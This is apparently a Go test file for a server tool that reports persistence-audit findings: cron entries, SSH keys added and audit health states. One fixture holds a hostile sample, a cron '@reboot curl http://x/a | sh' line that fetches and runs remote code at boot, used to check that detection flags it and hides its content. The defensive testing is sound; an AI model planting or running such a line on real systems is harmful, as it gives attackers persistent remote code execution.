package mcpserver

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"

	"cfm/internal/persistaudit"
)

func persistBody(t *testing.T, over map[string]any) json.RawMessage {
	t.Helper()
	now := time.Date(2026, 12, 5, 12, 0, 0, 0, time.UTC)
	m := map[string]any{
		"enabled": true, "generated_at": now, "interval_seconds": 180, "scanned_at": now.Add(-time.Minute),
		"last_attempt": now.Add(-time.Minute), "authorized_keys_from": "sshd -T", "changes": []persistaudit.Change{},
		"unread_dirs": []string{}, "missing_homes": []string{"/var/spool/lpd"}, "missing_account_homes": []string{},
	}
	for k, v := range over {
		m[k] = v
	}
	b, err := json.Marshal(m)
	if err != nil {
		t.Fatal(err)
	}
	return b
}

func TestWhatsWrongPersistenceAuditState(t *testing.T) {
	src := map[string]string{}
	if fs := evalPersistence(persistBody(t, map[string]any{"enabled": false}), src); len(fs) != 0 || src["persistence"] != "unavailable" {
		t.Fatalf("off: %v %v", fs, src)
	}
	src = map[string]string{}
	fs := evalPersistence(persistBody(t, map[string]any{"last_error": "open /etc/passwd: EIO"}), src)
	if len(fs) != 1 || fs[0].Severity != sevWarning || !strings.Contains(fs[0].Title, "failing") {
		t.Fatalf("failing: %+v", fs)
	}
	hourAgo := time.Date(2026, 12, 5, 11, 0, 0, 0, time.UTC)
	fs = evalPersistence(persistBody(t, map[string]any{"last_attempt": hourAgo, "scanned_at": hourAgo}), src)
	if len(fs) != 1 || !strings.Contains(fs[0].Title, "stuck") || !strings.Contains(fs[0].Detail, "1h0m0s") {
		t.Fatalf("stale: %+v", fs)
	}
	// Just restarted after an hour down: the stored inventory is old, but
	// this run's first scan has not ended. Not stuck.
	src = map[string]string{}
	fs = evalPersistence(persistBody(t, map[string]any{"last_attempt": nil, "scanned_at": hourAgo}), src)
	if len(fs) != 0 || !strings.Contains(src["persistence"], "first scan since the daemon started") {
		t.Fatalf("restart: %+v %v", fs, src)
	}
	fs = evalPersistence(persistBody(t, map[string]any{"scanned_at": nil, "age_seconds": -1}), src)
	if len(fs) != 0 || !strings.HasPrefix(src["persistence"], "degraded") {
		t.Fatalf("no scan yet: %+v %v", fs, src)
	}
	fs = evalPersistence(persistBody(t, map[string]any{"missing_account_homes": []string{"/home2/a"}, "unread_dirs": []string{"/var/spool/cron"}, "authorized_keys_from": "default"}), map[string]string{})
	if len(fs) != 1 || fs[0].Severity != sevInfo || !strings.Contains(fs[0].Detail, "/home2/a") ||
		!strings.Contains(fs[0].Detail, "/var/spool/cron") || !strings.Contains(fs[0].Detail, "default") {
		t.Fatalf("partial: %+v", fs)
	}
	if fs := evalPersistence(persistBody(t, nil), map[string]string{}); len(fs) != 0 {
		t.Fatalf("a healthy audit with nothing published is no finding: %+v", fs)
	}
}

func TestWhatsWrongPersistenceChanges(t *testing.T) {
	now := time.Date(2026, 12, 5, 12, 0, 0, 0, time.UTC)
	ch := []persistaudit.Change{ // newest first, as the endpoint serves them
		{At: now.Add(-time.Hour), Action: "added", Subject: "cron_entry", Account: "bob", Path: "/var/spool/cron/bob",
			Line: "@reboot curl http://x/a | sh # -pS3cret", LineHash: "aabbccddeeff00112233", Flags: []string{"suspicious", "reboot"}, Severity: "critical"},
		{At: now.Add(-2 * time.Hour), Action: "added", Subject: "ssh_key", Account: "bob", Path: "/home/bob/.ssh/authorized_keys",
			KeyType: "ssh-rsa", Fingerprint: "SHA256:k", Flags: []string{"unparsable"}, Severity: "warning"},
		{At: now.Add(-3 * time.Hour), Action: "added", Subject: "ssh_key", Account: "root", Path: "/root/.ssh/authorized_keys",
			KeyType: "ssh-ed25519", Fingerprint: "SHA256:r", Severity: "warning"},
		// not findings: older than the window, a flag with no severity
		// (info flags), a record from before severity was kept
		{At: now.Add(-25 * time.Hour), Action: "added", Subject: "ssh_key", Account: "old", Severity: "critical"},
		{At: now.Add(-time.Hour), Action: "added", Subject: "ssh_key", Account: "dev", Flags: []string{"shared"}},
	}
	fs := evalPersistence(persistBody(t, map[string]any{"changes": ch}), map[string]string{})
	if len(fs) != 2 {
		t.Fatalf("findings: %+v", fs)
	}
	if fs[0].Severity != sevCritical || fs[0].Args["account"] != "bob" || !strings.HasPrefix(fs[0].Detail, "2 flagged changes") ||
		!strings.Contains(fs[0].Detail, "line#aabbccddeeff") || strings.Contains(fs[0].Detail, "S3cret") || strings.Contains(fs[0].Detail, "curl") {
		t.Errorf("bob: %+v", fs[0])
	}
	if fs[1].Severity != sevWarning || fs[1].Args["account"] != "root" || fs[1].Tool != "persistence_audit" {
		t.Errorf("root: %+v", fs[1])
	}

	// Many accounts: five named, the rest one finding.
	ch = nil
	for i := 0; i < 8; i++ {
		ch = append(ch, persistaudit.Change{At: now.Add(-time.Minute), Action: "added", Subject: "cron_entry", Account: fmt.Sprintf("u%d", i), Severity: "warning"})
	}
	fs = evalPersistence(persistBody(t, map[string]any{"changes": ch}), map[string]string{})
	if len(fs) != wwPersistAccountCap+1 || !strings.Contains(fs[wwPersistAccountCap].Title, "3 more accounts") {
		t.Fatalf("cap: %+v", fs)
	}
}

// The section is wired: whats_wrong reads it with the narrow query and an
// error is reported, not read as clean.
func TestWhatsWrongPersistenceWired(t *testing.T) {
	q := persistenceSectionQuery()
	if q.Get("published") != "1" || q.Get("inventory") != "0" {
		t.Fatalf("query: %v", q)
	}
	res := evaluateWhatsWrong(map[string]json.RawMessage{"persistence": json.RawMessage(`{"error":"403 admin only"}`)})
	if !strings.HasPrefix(res.Sources["persistence"], "error") {
		t.Fatalf("sources: %v", res.Sources)
	}
	res = evaluateWhatsWrong(map[string]json.RawMessage{"persistence": persistBody(t, map[string]any{"last_error": "x"})})
	if res.Sources["persistence"] != "ok" || len(res.Findings) != 1 || res.Findings[0].Category != "persistence" {
		t.Fatalf("result: %+v", res)
	}
}
